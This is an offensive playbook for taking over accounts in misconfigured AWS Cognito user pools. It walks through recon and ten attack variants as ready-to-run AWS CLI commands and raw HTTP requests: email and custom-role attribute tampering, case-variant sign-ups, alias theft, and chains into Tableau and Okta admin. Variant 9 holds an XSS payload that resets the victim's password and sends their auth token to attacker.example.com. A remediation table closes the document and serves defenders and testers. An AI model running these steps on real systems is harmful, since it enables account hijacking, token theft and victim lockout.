# Cloud Identity Token Manipulation for Account Takeover

## Overview

AWS Cognito user pools surface consistent misconfigurations enabling ATO without exploiting platform bugs. Three root cause groups:

1. **Attribute write permissions** — client `WriteAttributes` too permissive; auth users overwrite sensitive standard attributes (`email`, `phone_number`) or dangerous custom (`custom:role`, `custom:userId`) without server validation.
2. **Identity-resolution assumptions** — app identifies users by mutable, non-unique value (email) vs immutable `sub` claim, and/or ignores `email_verified`.
3. **Self-registration gaps** — self-registration left enabled on non-public clients; `ForceAliasCreation` not disabled.

---

## Indicators of Vulnerability (Recon Checklist)

### Identify Cognito Usage

```bash
# Search JavaScript bundles for Cognito configuration
curl -s "https://target.example.com/static/js/main.js" \
  | grep -iE "cognito|userPoolId|clientId|aws_region|identityPoolId|AmazonCognitoIdentity"

# Identify Cognito region and pool from network traffic
curl -s "https://target.example.com/" \
  | grep -oiP 'cognito-idp\.[a-z0-9-]+\.amazonaws\.com'

# Extract ClientId from page source or JS bundles
curl -s "https://target.example.com/" \
  | grep -oiP 'clientId["'\''\\s:]+["'\'']\K[^"'\'']+'
```

### Probe App Client Configuration

```bash
# Enumerate app client settings — look for WriteAttributes and AllowedOAuthFlows
aws cognito-idp describe-user-pool-client \
  --user-pool-id <pool-id> \
  --client-id <client-id> \
  --region <region>
# Key fields to inspect:
#   WriteAttributes  → lists attributes the client can write; sensitive if email/custom:role present
#   AllowedOAuthFlows → determines which grant types are available
#   ExplicitAuthFlows → check for USER_PASSWORD_AUTH (allows direct username+password auth)
```

### Test Self-Registration

```bash
# Attempt self-registration even when no UI exists
aws cognito-idp sign-up \
  --client-id <client-id> \
  --username attacker@example.com \
  --password 'Test1234!' \
  --region <region>
# Successful result or UsernameExistsException → self-registration is enabled
```

### Test Attribute Mutability

```bash
# Test email writability (critical path)
aws cognito-idp update-user-attributes \
  --access-token <attacker_access_token> \
  --user-attributes Name=email,Value=test-probe@example.com \
  --region <region>

# Test email_verified writability
aws cognito-idp update-user-attributes \
  --access-token <attacker_access_token> \
  --user-attributes Name=email_verified,Value=true \
  --region <region>

# Test custom attribute writability
aws cognito-idp update-user-attributes \
  --access-token <attacker_access_token> \
  --user-attributes Name=custom:role,Value=admin \
  --region <region>
```

### User Enumeration via SignUp Bypass

```bash
# Even with "Prevent user existence errors" enabled, SignUp leaks username existence:
aws cognito-idp sign-up \
  --client-id <client-id> \
  --username target_username \
  --password TempPass123! \
  --user-attributes Name=email,Value=random@example.com \
  --region <region>
# UsernameExistsException → username exists
```

### Check for Cognito Auth in Intercepted Traffic

```http
POST / HTTP/1.1
Host: cognito-idp.us-east-1.amazonaws.com
X-Amz-Target: AWSCognitoIdentityProviderService.InitiateAuth
Content-Type: application/x-amz-json-1.1

{"AuthFlow":"USER_PASSWORD_AUTH","AuthParameters":{"USERNAME":"...","PASSWORD":"..."},"ClientId":"..."}
```

---

## Variant 1: Case-Sensitive Email Registration Bypass (Zero-Click ATO)

Cognito treats `testpoc1@example.com` and `tEstPoc1@example.com` as different internal usernames but issues `AccessToken`s that app resolves to same account (app normalizes email lowercase on lookup). Attacker bypasses app signup duplicate-email check by sending `SignUp` **directly** to Cognito IDP.

### Step 1: Find Direct Cognito Endpoint

```bash
# Application signup proxy: https://target.example.com/api/auth/signup  ← blocked
# Direct Cognito endpoint:  cognito-idp.<region>.amazonaws.com           ← not blocked
```

### Step 2: Register Case-Variant Account Directly

```http
POST / HTTP/2
Host: cognito-idp.<region>.amazonaws.com
Content-Type: application/x-amz-json-1.1
X-Amz-Target: AWSCognitoIdentityProviderService.SignUp

{
  "ClientId": "<client_id>",
  "Username": "tEstPoc1@example.com",
  "Password": "AttackerPassword!@#_",
  "UserAttributes": [],
  "ValidationData": [
    {
      "Name": "password",
      "Value": "AttackerPassword!@#_"
    }
  ]
}
```

Successful response:

```json
{"UserConfirmed": true, "UserSub": "b627..."}
```

### Step 3: Authenticate with Case-Variant Email via AWS CLI

```bash
aws cognito-idp initiate-auth \
  --auth-flow USER_PASSWORD_AUTH \
  --client-id <client_id> \
  --auth-parameters USERNAME=tEstPoc1@example.com,PASSWORD=AttackerPassword!@#_ \
  --region <region>
```

### Step 4: Inject AccessToken into Application Session

Replace session cookie or Authorization header with `AccessToken`. App resolves case-variant email to victim's account.

**Persistence**: Victim password change does NOT revoke attacker's case-variant account or creds.

---

## Variant 2: Dual Username / Cross-Provider Email Collision

Cognito assigns different `Username` values per auth method:

| Auth method | Username format |
|---|---|
| Email/password | UUID, e.g. `3b84472e-...` |
| Google OAuth | `google_107427578229...` |

Both share email but different `sub` claims. Attacker holding email/password token calls `update-user-attributes` to overwrite email with victim's — Cognito doesn't enforce email uniqueness across IdPs.

```bash
# Step 2: Change email on the email/password identity to the victim's email
aws cognito-idp update-user-attributes \
  --region us-west-2 \
  --access-token <attacker_email_password_token> \
  --user-attributes Name=email,Value=victim@example.com
```

---

## Variant 3: Privilege Escalation via Custom Attribute Injection at Sign-Up

If client's `WriteAttributes` includes `custom:role` and server doesn't validate values post-auth, any user sets `custom:role: ADMIN` at registration.

```http
POST /oauth2/token HTTP/1.1
Host: target.auth.us-east-1.amazoncognito.com
Content-Type: application/x-amz-json-1.1

{
  "username": "attacker@example.com",
  "password": "Password1!",
  "userAttributes": [
    {"Name": "email", "Value": "attacker@example.com"},
    {"Name": "custom:role", "Value": "ADMIN"}
  ]
}
```

### Attribute Names to Try

```
role           custom:role
admin          custom:admin
isAdmin        custom:isAdmin
accountType    custom:accountType
tier           custom:tier
subscriptionLevel
custom:userId  custom:profile
```

---

## Variant 4: ForceAliasCreation — Alias Theft / Account Lockout

`ForceAliasCreation` flag in `ConfirmSignUp` intended for phone-porting. Attacker registers with same `custom:userId` as existing user + sends `ForceAliasCreation: true` → Cognito reassigns alias to new account → original user locked out.

### Registration Step

```http
POST / HTTP/1.1
Host: cognito-idp.<region>.amazonaws.com
X-Amz-Target: AWSCognitoIdentityProviderService.SignUp
Content-Type: application/x-amz-json-1.1

{
  "ClientId": "<app_client_id>",
  "Username": "attacker@example.com",
  "Password": "Password123!",
  "UserAttributes": [
    {"Name": "email", "Value": "attacker@example.com"},
    {"Name": "custom:userId", "Value": "<victim_user_id>"}
  ]
}
```

### Confirmation Step with ForceAliasCreation

```http
POST / HTTP/1.1
Host: cognito-idp.<region>.amazonaws.com
X-Amz-Target: AWSCognitoIdentityProviderService.ConfirmSignUp
Content-Type: application/x-amz-json-1.1

{
  "ClientId": "<app_client_id>",
  "Username": "attacker@example.com",
  "ConfirmationCode": "<otp_from_attacker_email>",
  "ForceAliasCreation": true
}
```

---

## Variant 5: Pre-ATO via Email Attribute Manipulation (15-Minute Reconciliation Window)

App's profile-edit UI exposes only `given_name`/`family_name`, but backend passes `UserAttributes` array to Cognito unfiltered. Attacker adds `email` to update request. Cognito accepts without verification → attacker registers new account with victim's email. After ~15-min reconciliation, victim's email resolves to attacker-controlled account.

### Step 1: Discover Hidden Writable Attributes

```http
PATCH /api/users/profile HTTP/1.1
Host: target.example.com
Authorization: Bearer <attacker_token>
Content-Type: application/json

{
  "UserAttributes": [
    {"Name": "given_name", "Value": "Attacker"},
    {"Name": "family_name", "Value": "Test"}
  ]
}
```

Probe error messages — `"email"` → 200 OK (valid and writable).

### Step 2: Add Email Attribute to Claim Victim's Email

```http
PATCH /api/users/profile HTTP/1.1
Host: target.example.com
Authorization: Bearer <attacker_token>
Content-Type: application/json

{
  "UserAttributes": [
    {"Name": "given_name", "Value": "Attacker"},
    {"Name": "family_name", "Value": "Test"},
    {"Name": "email", "Value": "victim@example.com"}
  ]
}

# Response: 200 OK — email changed without verification; email_verified is now false
```

### Step 3: Trigger Reconciliation via Registration Attempt

```http
POST /api/auth/register HTTP/1.1
Host: target.example.com
Content-Type: application/json

{
  "email": "victim@example.com",
  "password": "VictimNewPassword123"
}

# Response: "Your account is temporarily not available. Please try to log in in 15 minutes."
```

### Step 4: Log in as Victim After Window Expires

```http
POST /api/auth/login HTTP/1.1
Host: target.example.com
Content-Type: application/json

{
  "email": "victim@example.com",
  "password": "AttackerOriginalPassword"
}

# Response: 200 OK — authenticated as victim's account
```

**Victim impact**: Reset fails ("email is not registered or verified"). Victim fully locked out.

---

## Variant 6: Direct UpdateUserAttributes Bypass — Email Hijack and Account Suspension

App UI requires confirmation codes to change email, but Cognito `UpdateUserAttributes` API directly accessible with any valid access token. Attacker calls API directly, bypassing UI controls. Refresh token survives email change (Cognito tokens are stateless JWTs).

```http
POST https://cognito-idp.<region>.amazonaws.com/ HTTP/1.1
Content-Type: application/x-amz-json-1.1
X-Amz-Target: AWSCognitoIdentityProviderService.UpdateUserAttributes

{
  "AccessToken": "<attacker_access_token>",
  "UserAttributes": [
    {
      "Name": "email",
      "Value": "victim@example.com"
    }
  ]
}
```

---

## Variant 7: Case Sensitivity Mismatch — Application Normalises Email, Cognito Does Not

App normalizes email lowercase for lookup. Cognito stores email case-sensitively. Attacker changes Cognito email to case-variant of victim's. App maps variant to victim. `email_verified` becomes `false` but app doesn't check.

```bash
# Step 3: Change email to case-variant of victim's email
aws cognito-idp update-user-attributes \
  --region us-east-1 \
  --access-token <access_token> \
  --user-attributes Name=email,Value=Victim@example.com
# Note: uppercase first letter; email_verified becomes false

# Step 4: Log in to the application with attacker credentials
# Application normalises "Victim@example.com" → "victim@example.com"
# Matches victim's account → authenticated as victim
```

---

## Variant 8: Password Retention After Admin Password Set

When admin sets temporary password and user never completes "forced change password", admin password may persist alongside user's own.

```bash
# Attempt authentication with the admin-set password after victim changed theirs
aws cognito-idp initiate-auth \
  --auth-flow USER_PASSWORD_AUTH \
  --client-id <client_id> \
  --auth-parameters USERNAME=victim@example.com,PASSWORD=<initial_admin_password> \
  --region <region>
# If successful, the admin password was never invalidated
```

---

## Variant 9: XSS and Error Log Chains to ATO

### XSS to Token Exfiltration and Account Takeover

```javascript
// XSS payload: steal session token and trigger password change
fetch('/api/user/change-password', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'X-CSRF-Token': getCsrf()   // obtain CSRF token from DOM if required
  },
  body: JSON.stringify({
    newPassword: 'Hacked!123',
    confirmPassword: 'Hacked!123'
  })
}).then(() => {
  // Also exfiltrate session for immediate access
  new Image().src =
    'https://attacker.example.com/steal?token=' + localStorage.getItem('auth_token');
});
```

### Error Log Exposure Chain

```bash
# Fuzz for exposed log files
ffuf -u https://target.example.com/FUZZ -w common-files.txt \
  -mc 200 -t 50 \
  -w <(echo -e "error.log\nerror_log\ndebug.log\napp.log\nserver.log\nlogs/error.log")

# On a hit, grep for tokens, sessions, or credentials
curl -s "https://target.example.com/error.log" | grep -iE "token|session|reset|password"
```

---

## Variant 10: Multi-Integration Chain — Cognito + Okta + Tableau Privilege Escalation

JS bundle exposes Cognito client IDs + Tableau URLs for all environments. Self-registration enabled. API Gateway validates JWT existence but uses email from URL parameter (not JWT identity) for Tableau trusted auth ticket. Okta custom profile fields including `tableauusername` user-editable.

### Step 1: Extract Configuration from JavaScript

```bash
curl -s "https://target.example.com/static/js/main.js" \
  | grep -i "cognito\|tableau\|client_id\|pool"
```

### Step 2: Self-Register via Cognito API (Chain 1)

```bash
aws cognito-idp sign-up \
  --client-id <cognito_client_id> \
  --username attacker@example.com \
  --password 'P@ssw0rd123!' \
  --region <region>

aws cognito-idp initiate-auth \
  --client-id <cognito_client_id> \
  --auth-flow USER_PASSWORD_AUTH \
  --auth-parameters USERNAME=attacker@example.com,PASSWORD='P@ssw0rd123!' \
  --region <region>
```

### Step 3: Forge JWT by Updating User Attributes

```bash
aws cognito-idp update-user-attributes \
  --access-token <access_token> \
  --user-attributes \
    Name=email,Value=admin@target.example.com \
    Name=custom:role,Value=admin \
    Name=custom:profile,Value=admin_profile \
  --region <region>
```

### Step 4: Escalate to Tableau Admin via Trusted Auth Ticket

```http
# API Gateway validates only that a JWT exists — it uses the URL parameter for identity
GET /api/tableau/ticket?email=admin@target.example.com HTTP/1.1
Host: target.example.com
Authorization: Bearer <forged_jwt>

# Response:
{"ticket": "ABC123..."}
```

```http
GET /trusted/ABC123.../views HTTP/1.1
Host: tableau.target.example.com
```

### Step 5: Okta Custom Field Exploitation (Chain 2)

```http
PUT /api/v1/users/me HTTP/1.1
Host: idp.target.example.com
Authorization: Bearer <okta_token>
Content-Type: application/json

{
  "profile": {
    "tableauusername": "admin"
  }
}

# Log out and back in — application uses tableauusername from Okta profile
# → full Tableau Server Admin access
```

### Step 6: Unauthenticated Dev Environment Access (Chain 3)

```bash
# The dev Tableau URL from main.js does not require a JWT for ticket retrieval
curl -s "https://dev-tableau.target.example.com/trusted/" \
  -d "username=admin&target_site=Default"
# Returns: Tableau session ticket → exchange for Server Admin access
```

---

## Validation and Impact Demonstration

```bash
# Use access token for authenticated API calls
curl -H "Authorization: Bearer <access_token>" \
  https://api.target.example.com/user/profile

# Verify email attribute was changed
aws cognito-idp get-user \
  --access-token <attacker_access_token> \
  --region <region>
# Look for: email → victim's email, email_verified → false

# Demonstrate victim lockout by attempting password reset via application
# Expected: "email is not registered or verified" or "Invalid username"
```

---

## Key Takeaways

| Issue | Attack primitive | Remediation |
|---|---|---|
| Email writable without verification | Variants 1, 2, 5, 6, 7 | Mark `email` non-writable in client WriteAttributes; Lambda trigger to re-verify on change |
| App uses `email` not `sub` for identity | Variants 1, 7 | Identify users by immutable `sub` claim from JWT |
| `email_verified` not checked | Variant 7 | Always gate access on `email_verified: true`; re-verify on email change |
| Custom attributes writable, no server validation | Variants 3, 10 | Server-side allowlist of modifiable attributes; treat custom:role as server-assigned only |
| `ForceAliasCreation` not disabled | Variant 4 | Disable; validate alias uniqueness before registration |
| Self-registration on non-public clients | Variants 4, 10 | Disable (`AllowAdminCreateUserOnly: true`) for internal pools |
| Admin password not invalidated on user change | Variant 8 | User password change invalidates admin temp creds |
| API Gateway uses URL parameter for identity | Variant 10 | Extract identity from validated JWT claims, never user params |
| Okta custom fields affect authz, user-editable | Variant 10 | Mark authz-critical Okta profile fields as admin-only write |
| Dev environment public, no auth | Variant 10 | Restrict dev/staging to internal networks; same auth controls |
| JS bundle exposes non-prod configs | Variant 10 | Exclude non-prod config from production builds |
